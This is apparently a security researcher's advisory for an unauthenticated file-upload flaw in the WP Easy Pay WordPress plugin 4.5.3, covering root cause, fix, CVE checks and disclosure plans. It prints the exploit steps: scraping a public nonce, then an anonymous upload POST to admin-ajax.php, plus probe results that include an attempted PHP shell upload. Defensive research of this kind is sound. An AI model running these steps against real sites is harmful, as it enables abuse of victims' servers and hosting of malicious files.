# WP Easy Pay ≤ 4.5.3 — Unauthenticated File Upload (CWE-434 / CWE-862)

- **Plugin:** WP Easy Pay – Payment and Donation form Builder for Square (`wp-easy-pay`), free/lite (~10k installs)
- **Version tested:** 4.5.3 (latest at time of test) — WordPress 7.0.1, PHP 8.3.32
- **Class:** Unauthenticated file upload (missing authorization on an upload action), **MIME-restricted**
- **KB id:** `a3f01d0f29a1ff52` · **Status:** Confirmed (engine3 dynamic, local Docker)
- **CVSS 3.1 (proposed):** `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:L` ≈ **5.4 (Medium)**

## Summary
The nopriv AJAX action `wpep_file_upload` lets a **logged-out** visitor upload files to
`wp-content/uploads/` with no authorization. The only gate is the `payment_nonce`, a CSRF
token that the plugin renders into every public payment form — an anonymous attacker simply
scrapes it. Uploads are constrained to WordPress' default-allowed MIME types (no `upload_mimes`
filter widens them), so this is **not** RCE and **not** stored XSS; the impact is
unauthenticated storage abuse / disk exhaustion and arbitrary file hosting on the victim domain.

## Root cause
`modules/payments/square-payments.php`
```php
add_action( 'wp_ajax_wpep_file_upload',        'wpep_file_upload' );
add_action( 'wp_ajax_nopriv_wpep_file_upload', 'wpep_file_upload' );   // <-- unauthenticated

function wpep_file_upload() {
    if ( ! wpep_verify_payment_post_nonce() ) { wp_die( ... ); }        // only gate = public nonce
    ...
    $files            = $_FILES['file'];
    $upload_overrides = array( 'test_form' => false );                 // no 'mimes' allowlist
    $movefile = wp_handle_upload( $uploadedfile, $upload_overrides );  // writes to uploads/
    ...
    wp_die( wp_json_encode( array( 'uploaded_file_url' => $uploaded_fileurls[0], ... ) ) );
}
```
There is **no** `current_user_can()` check and **no** binding to an actual in-progress payment
or form submission. Any caller holding a valid `payment_nonce` reaches `wp_handle_upload()`.

## Reachability (why it is unauthenticated)
- `wpep_verify_payment_post_nonce()` (`modules/security/request-validation.php:113`) is the sole
  guard: `wp_verify_nonce( $_POST['wpep_payment_nonce'], 'payment_nonce' )`.
- That nonce is minted for **every frontend visitor** and rendered in the public payment form:
  - `modules/render_forms/form-render-shortcode.php:407` — `wp_localize_script( ... 'wpep_payment_nonce' => wp_create_nonce('payment_nonce') )`
  - `views/frontend/parent-view.php:267` and `views/frontend/popup-form.php:194` — hidden `<input name="wpep_payment_nonce" value="<?php echo wp_create_nonce('payment_nonce'); ?>">`
- A WordPress nonce is a CSRF token, **not** authorization for an anonymous caller. A logged-out
  attacker reads it from any page displaying a `[wpep-form]` (the plugin's normal deployment is a
  public HTTPS payment page), then POSTs to `admin-ajax.php` with no cookies.

## Dynamic confirmation (local Docker, no third party contacted)
Form `[wpep-form id=14]` published on page 15. Lab runs over HTTP, so a one-line mu-plugin set
`$_SERVER['HTTPS']='on'` to mirror the HTTPS deployment the shortcode requires (`is_ssl()`), plus a
dummy Square test token so the form renders. Both are just deployment simulation — a real payment
site is HTTPS with Square configured, and there the nonce is publicly present with no shim.
```
# 1) Anonymous GET (no cookies) scrapes the public nonce:
<input ... name="wpep_payment_nonce" value="09da18383b" />

# 2) Anonymous multipart POST (no cookies):
POST /wp-admin/admin-ajax.php
  action=wpep_file_upload
  wpep_payment_nonce=09da18383b
  file=@rt_proof.txt
-> {"uploaded_file_url":"http://localhost:8080/wp-content/uploads/2026/07/rt_proof.txt", ...}
   (file is then publicly retrievable at that URL)

# 3) Type probing (honest severity):
  rt_proof.txt (text/plain)   -> ACCEPTED
  GIF89a image (image/jpeg)   -> ACCEPTED (saved as .gif)
  rt_shell.php                -> {"error":"Sorry, you are not allowed to upload this file type."}
  rt_x.svg  (image/svg+xml)   -> REJECTED
  rt_x.html (text/html)       -> REJECTED
```
No cookies at any step → unauthenticated. `.php`/`.svg`/`.html` are blocked by
`wp_handle_upload`'s default `wp_check_filetype_and_ext` (no `upload_mimes` filter in the plugin).

## Impact (honest)
- **Unauthenticated** upload of WordPress default-allowed types (images, PDF, docs, audio, video,
  archives, txt) to `wp-content/uploads/`, unlimited and unrate-limited, from any anonymous client.
- **Not** RCE (php/phtml blocked) and **not** stored XSS (svg/html blocked).
- Realistic abuse: disk exhaustion (availability), and hosting arbitrary attacker files
  (phishing/malware payloads, warez) under the victim's domain, TLS and reputation.
- Also on the same public-nonce surface (recorded separately, `needs_review`, not lab-confirmable
  without live Square): `wpep_delete_cof` deletes arbitrary Square cards-on-file given opaque
  customer/card IDs; `wpep_payment_request` reads `$_POST['amount']` verbatim (client-controlled
  charge amount) and writes `cof_to_use`/`customer_id_to_use` options unauthenticated.

## Fix
Bind the upload to an authenticated context or a validated in-progress submission, rate-limit, and
restrict to the exact types the form needs:
```php
if ( ! wpep_verify_payment_post_nonce() ) { wp_die( ... ); }
$upload_overrides = array(
    'test_form' => false,
    'mimes'     => array( 'jpg|jpeg|jpe' => 'image/jpeg', 'png' => 'image/png',
                          'gif' => 'image/gif', 'pdf' => 'application/pdf' ),
);
```
(A public CSRF nonce is not authorization; ideally require login and associate the upload with a
specific form/payment, or move the upload behind the completed payment step.)

## CVE due-diligence (engine6)
Quick check flagged a **CWE-862 collision** with **CVE-2026-12738**; investigated and it is **not**
a duplicate. All three known `wp-easy-pay` CVEs are different endpoints:
- **CVE-2026-12738** — `funct_wpep_draft_confirm` authz bypass, subscriber+, set arbitrary posts to
  draft, ≤4.5.0. **Patched in 4.5.1** by adding `wpep_ajax_get_valid_payment_form()` which does
  `current_user_can($cap,$form_id)` + post-type check (verified present in 4.5.3 — hence that
  handler is *not* the finding here).
- **CVE-2024-5861** — `wpep_square_disconnect()` missing capability, unauth, ≤4.2.3.
- **CVE-2021-4411** — `wpep_download_transaction_in_excel()` CSRF, ≤3.2.3.
None covers `wpep_file_upload`. My finding is a distinct function, unauthenticated (not subscriber+),
file-upload impact, present in 4.5.3 (latest). **Verdict: probably_new** (search-depth). The vendor
is actively patching authz issues (4.5.1), so **human confirmation is required before disclosure**.

## Disclosure
Local research finding only. Venue note: this is MIME-restricted, so it does **not** meet
Patchstack's "arbitrary file upload (full path+extension control)" bounty bar → **WPScan** (accepts
unauthenticated upload / broken access control and issues CVEs). Responsible disclosure to the
vendor requires user approval (not yet performed).
